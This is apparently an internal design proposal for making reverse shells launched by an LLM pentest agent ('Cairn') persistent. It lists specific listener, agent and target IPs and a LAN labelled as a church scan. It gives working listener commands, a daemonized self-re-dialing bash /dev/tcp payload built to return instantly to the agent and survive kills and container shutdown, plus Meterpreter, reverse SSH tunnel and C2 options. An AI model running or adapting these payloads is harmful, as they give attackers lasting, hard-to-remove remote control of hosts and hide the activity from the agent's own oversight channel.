# Reverse shell reliability proposal

Status: proposed, not implemented. Scope: keep callback sessions alive across the
Cairn agent's pre-flight connect test and arbitrary connection drops.

Infrastructure (from `rshell.txt`):

| Role | Host |
|------|------|
| Listener (Hetnzer box) | `46.225.243.50:4444` |
| Cairn host egress IP | `88.196.188.170` |
| Authorized target (OVH box, juice-shop) | `15.235.234.186` |
| Assessment LAN (`proj_001` "church1 scan") | `10.5.0.0/24`, worker at `10.5.0.27` |

## 1. Symptom

The agent is instructed to run the reverse shell (`rshell.txt:12`). The listener
receives one short-lived connection (the "cairn agent test"), then the agent
reports the rshell command failed. Sessions never survive.

## 2. Root causes

1. **Pre-flight probe.** The worker (LLM agent) verifies reachability before
   running the payload: a bare TCP connect-and-close to `46.225.243.50:4444`.
   This is the "test" connection observed.
2. **Single-shot listener.** The ncat line (`rshell.txt:22`,
   `ncat -lvnp 4444 --allow 88.196.188.170`) accepts exactly one connection;
   without `-k`, ncat exits when the probe disconnects. The real payload then
   gets `Connection refused` and the one-liner exits nonzero — the agent
   records failure. The socat line (`rshell.txt:8`, with `fork`) does not have
   this flaw.
3. **Allowlist foot-gun.** `--allow 88.196.188.170` permits only the Cairn
   host's egress. A payload executed on the OVH box (`15.235.234.186`) or any
   other source is rejected even with `-k`.
4. **Blocking payload vs. agent exec channel.** `bash -i >& /dev/tcp/... 0>&1`
   redirects stdio to the socket, so the agent's synchronous tool call sees no
   output and never returns: it hangs until the worker's tool timeout, then is
   killed, dropping the session ("connect then drop"). Non-daemonized children
   also die with the agent's process group, and the worker container is stopped
   at project completion (`container.completed_action: stop`), killing
   everything inside it.

Evidence caveat: neither `data/cairn/cairn.db` (via the API), worker logs, nor
dispatcher logs contain a trace of the rshell attempt — only `proj_001` LAN
discovery facts. The sequencing above is inferred from the listener/payload
lines used and the observed behavior.

## 3. Proposed fix

### Listener (Hetnzer box, multi-session, probe-proof)

```sh
sudo ufw allow 4444/tcp

# Option A — socat: pty'd bash per connection
sudo socat TCP-LISTEN:4444,reuseaddr,fork EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane

# Option B — netcat with -k (keep listening) + source whitelist
rlwrap ncat -klvp 4444 --allow 88.196.188.170,15.235.234.186
# shell-per-connection variant, like socat EXEC (no pty):
ncat -klvp 4444 -e /bin/bash --allow 88.196.188.170,15.235.234.186
```

- Option A `fork`: one child per connection; the parent keeps listening. Probes
  are absorbed by a throwaway child.
- Option B `-k`: ncat keeps listening after each connection closes — the
  pre-flight probe no longer kills the listener. Fixes `rshell.txt:22` (which
  lacked `-k`). Requires Nmap's ncat (`apt install ncat`, already in
  `rshell.txt:21`); traditional/BSD netcat has no `-k`.
- `--allow` takes a comma-separated whitelist of IPs/CIDRs; rejected sources
  are accepted then closed immediately. Authorized sources:
  `88.196.188.170` — Cairn host egress; church LAN hosts (`10.5.0.0/24`) share
  this public IP behind the router NAT — confirm with `curl -4 ifconfig.me`
  from a LAN host; `15.235.234.186` — OVH box payloads. Long lists: `--allowfile
  /etc/ncat.allow` (same syntax, one entry per line).
- Alternative whitelist gate without `--allow`: per-source ufw rules
  (`sudo ufw allow from 88.196.188.170 to any port 4444 proto tcp`). Valid here
  because ncat is a host process, not a Docker-published port (cf. `tests/fw.sh`
  for the DOCKER-USER exception). Locking 4444 in ufw first, then letting ncat
  see only known sources, is belt-and-braces.
- Persistence across ssh disconnects: run under `systemd-run`/`tmux`, or wrap
  in a restart loop.

### Payload (returns instantly, survives kills, re-dials forever)

```sh
setsid bash -c 'while :; do bash -i >& /dev/tcp/46.225.243.50/4444 0>&1; sleep 5; done' </dev/null >/dev/null 2>&1 &
```

- `&` + wrapper stdio to `/dev/null`: the visible command returns immediately —
  the agent's tool call sees success, not a hang.
- `setsid`: own session/process group — survives the agent killing its process
  group or closing the exec channel.
- `while/sleep 5` loop: re-establishes within 5 s of any drop (probe, idle
  reset, agent restart).
- Run on the target, not in the worker container, for persistence beyond the
  project lifecycle.
- Targets without `/dev/tcp`: reuse the python variant (`rshell.txt:14`) inside
  the same daemonized retry loop.

## 4. Alternatives (analogs that survive the initial test)

Ranked by fit; all absorb the pre-flight probe without dying.

1. **pwncat-cs** — already installed on the listener box (`rshell.txt:28-29`).
   Multi-session listener that survives connects/drops; dropped sessions
   re-attach/reconnect. Lightest change. `pwncat-cs -lp 4444`.
2. **Metasploit `multi/handler` + stageless Meterpreter** — canonical:
   `ExitOnSession=false` keeps the handler listening indefinitely. Wrap the
   msfvenom payload in the same `setsid`+retry loop for re-dial after drops.
   Available in the Kali worker image for worker-side payload builds.
3. **socat `fork` / `ncat -k`** — §3 Options A/B; zero new tooling, correct
   variants already in `rshell.txt`.
4. **autossh reverse SSH tunnel** — self-healing by design, full PTY:
   `autossh -M 0 -f -N -R 127.0.0.1:2222:127.0.0.1:22 user@46.225.243.50`
   with `ServerAliveInterval 15`, `-o ExitOnForwardFailure=yes`. Probes to the
   forwarded port consume nothing.
5. **Full C2 (Sliver / Havoc / Mythic)** — implants daemonize and re-register
   over HTTP(S) with jitter; sessions re-attach after drops by design. Only if
   this becomes a recurring workflow.

## 5. Agent-side verification (structural)

An agent cannot drive an interactive shell — it only sees output that returns
on its own exec channel. For Cairn to verify a callback autonomously:

- Daemonized payload (section 3) additionally writes a log:
  `exec >>/tmp/rshell.log 2>&1` inside the loop body via `tee`.
- Steer the agent (project hint) to verify on its own channel, e.g.
  `cat /tmp/rshell.log`, a fresh `timeout 3 bash -c '</dev/tcp/46.225.243.50/4444'`
  probe, or `pgrep -f dev/tcp`.
- The interactive side stays human-driven from the listener box.

## 6. Acceptance criteria

1. Five consecutive probe connects (`nc -z` from the Cairn host) do not stop
   the listener (`ss -lntp | grep 4444` still shows it).
2. Payload run from the target: agent's tool call returns immediately (no
   timeout), a session appears on the listener.
3. Kill the session on the listener side; payload re-connects within ~5 s.
4. Same behavior after `docker restart cairn-dispatch-proj_001` (payload on
   the target keeps re-dialing).